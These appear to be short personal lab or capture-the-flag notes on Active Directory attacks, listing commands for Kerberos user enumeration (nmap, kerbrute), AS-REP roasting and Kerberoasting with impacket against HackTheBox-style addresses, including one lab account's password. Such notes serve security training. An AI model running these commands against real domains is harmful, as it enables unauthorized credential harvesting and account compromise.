
Objective
Find out usernames and credentials. Also check for known vulnerabilities to be exploited.

# Walkthrough

## Enumerate users
`nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='domain.com' 10.10.10.179`

impacket-GetNPUsers domain.com/ -dc-ip 10.10.10.179 -request

impacket-GetNPUsers -dc-ip 10.10.10.179 -no-pass domain.com/username


impacket-GetUserSPNs active.htb/svc_tgs:GPPstillStandingStrong2k18 -dc-ip 10.10.10.100 -request
if clock skew too great → ntpdate 10.10.10.100

Kerbrute
/home/kali/go/bin/kerbrute userenum -d domain.com /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt --dc 10.10.10.179
